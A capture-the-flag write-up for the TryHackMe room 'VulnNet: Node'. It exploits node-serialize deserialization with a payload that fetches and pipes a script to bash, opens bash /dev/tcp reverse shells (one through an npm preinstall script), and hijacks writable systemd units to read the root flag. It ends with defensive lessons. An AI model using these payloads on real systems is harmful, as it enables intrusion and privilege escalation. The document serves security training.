# TryHackMe - VulnNet: Node

* **Platform:** TryHackMe
* **Room:** VulnNet: Node
* **Difficulty:** Easy
* **Tools Used:** Nmap, Gobuster, Burp Suite, Node.js, Netcat, npm, systemctl

## TL;DR Summary

```text
Port Enumeration
        ↓
Node.js Session Cookie
        ↓
Base64 Cookie Manipulation
        ↓
node-serialize Deserialization
        ↓
Reverse Shell as www
        ↓
npm Preinstall Abuse
        ↓
serv-manage User
        ↓
Writable systemd Timer and Service
        ↓
Root Flag Retrieved
```

## Enumeration

I started with a full TCP scan.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE VERSION
22/tcp   open  ssh
8080/tcp open  http    Node.js Express framework
```

I enumerated the web application on port 8080.

```bash
gobuster dir -u http://$ip:8080 -w /usr/share/wordlists/dirb/common.txt

/img        (Status: 301)
/login      (Status: 200)
/css        (Status: 301)
/Login      (Status: 200)
```

The application displayed a login page and set a session cookie.

## Analysis

### Session Cookie

I inspected the cookie in Burp Suite.

```bash
curl -i http://$ip:8080/login

Set-Cookie: session=********************************; Path=/
```

The value was URL encoded and Base64 encoded. After decoding it, I found a JSON object.

```bash
echo '********************************' | base64 -d

{"username":"Guest","isGuest":true,"encoding":"utf-8"}
```

I changed the username and guest status to test whether the application trusted client-side session data.

```bash
echo '{"username":"Admin","isGuest":false,"encoding":"utf-8"}' | base64 -w0

********************************
```

The modified cookie changed the displayed username, but it did not provide code execution. I then sent malformed cookie data to observe the error response.

```bash
curl -s -H "Cookie: session=********************************" http://$ip:8080/

SyntaxError: Unexpected end of JSON input
at Object.exports.unserialize
at /home/www/VulnNet-Node/node_modules/node-serialize/lib/serialize.js
```

The stack trace revealed the vulnerable `node-serialize` library. This library was insecurely deserializing user-controlled objects.

## Exploitation

### Node.js Deserialization

I prepared a `node-serialize` function payload that uses Node's `child_process` module to connect back to my listener.

```bash
cat > payload.json <<'EOF'
{"username":"_$$ND_FUNC$$_function (){var cp=require('child_process');cp.exec('curl http://10.10.10.20:8000/shell.sh | bash')}()","isGuest":false,"encoding":"utf-8"}
EOF

cat payload.json
{"username":"_$$ND_FUNC$$_function (){var cp=require('child_process');cp.exec('curl http://10.10.10.20:8000/shell.sh | bash')}()","isGuest":false,"encoding":"utf-8"}
```

The reverse-shell script was hosted from my machine.

```bash
cat > shell.sh <<'EOF'
bash -i >& /dev/tcp/10.10.10.20/4444 0>&1
EOF

python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000

nc -lvnp 4444
listening on [any] 4444 ...
```

I encoded the JSON payload and replaced the session cookie.

```bash
base64 -w0 payload.json

********************************

curl -s -H "Cookie: session=********************************" http://$ip:8080/

Connection received
www@vulnnet-node:~$ whoami
www
```

The insecure deserialization provided a shell as the `www` user.

### npm Privilege Escalation

I checked the local users and sudo permissions.

```bash
cat /etc/passwd | grep '/bin/bash'

root:x:0:0:root:/root:/bin/bash
www:x:1000:1000:,,,:/home/www:/bin/bash
serv-manage:x:1001:1001:,,,:/home/serv-manage:/bin/bash

sudo -l

User www may run the following commands:
    (serv-manage) NOPASSWD: /usr/bin/npm
```

The `npm` binary executes package lifecycle scripts. I created a package with a `preinstall` script that opened a shell.

```bash
mkdir -p /tmp/npm-privesc
cd /tmp/npm-privesc

echo '{"scripts":{"preinstall":"bash -c \"bash -i >& /dev/tcp/10.10.10.20/4444 0>&1\"}}' > package.json

nc -lvnp 4444
sudo -u serv-manage /usr/bin/npm install --unsafe-perm

serv-manage@vulnnet-node:/tmp/npm-privesc$ whoami
serv-manage
```

I read the user flag from the new user's home directory.

```bash
cat /home/serv-manage/user.txt
********************************
```

## Privilege Escalation

### systemd Timer and Service

I checked the sudo permissions for `serv-manage`.

```bash
sudo -l

User serv-manage may run the following commands:
    (root) NOPASSWD: /bin/systemctl start vulnnet-auto.timer
    (root) NOPASSWD: /bin/systemctl stop vulnnet-auto.timer
    (root) NOPASSWD: /bin/systemctl daemon-reload
```

I inspected the related systemd unit files.

```bash
cat /etc/systemd/system/vulnnet-auto.timer
[Timer]
OnBootSec=0min
OnCalendar=*:0/30
Unit=vulnnet-job.service

cat /etc/systemd/system/vulnnet-job.service
[Service]
Type=forking
ExecStart=/bin/df
```

The unit files were writable by `serv-manage`. I changed the timer to run every five seconds and replaced the service command with a command that copied the root flag into my home directory.

```bash
cat > /etc/systemd/system/vulnnet-auto.timer <<'EOF'
[Unit]
Description=VulnNet timer

[Timer]
OnBootSec=0min
OnCalendar=*:*:0/5
Unit=vulnnet-job.service

[Install]
WantedBy=basic.target
EOF

cat > /etc/systemd/system/vulnnet-job.service <<'EOF'
[Unit]
Description=VulnNet job

[Service]
Type=oneshot
ExecStart=/bin/cp /root/root.txt /home/serv-manage/root.txt
ExecStart=/bin/chown serv-manage:serv-manage /home/serv-manage/root.txt
EOF
```

I reloaded and restarted the timer.

```bash
sudo /bin/systemctl daemon-reload
sudo /bin/systemctl stop vulnnet-auto.timer
sudo /bin/systemctl start vulnnet-auto.timer

sleep 6
cat /home/serv-manage/root.txt
********************************
```

The saved result records privileged service execution and retrieval of the root flag. It does not demonstrate an interactive root session.

## What We Learned

* Client-controlled session data requires server-side integrity checks and authorization; signing alone does not make unsafe deserialization secure.
* Base64 encoding does not provide integrity or confidentiality.
* Node.js deserialization of untrusted data can lead to remote code execution.
* npm lifecycle scripts execute during package installation and should not be run with unnecessary privileges.
* systemd unit files must be writable only by root.
* Sudo permissions for service management can become root execution when unit files are modifiable.
* Enumeration of application errors and stack traces often reveals the technology and filesystem paths.
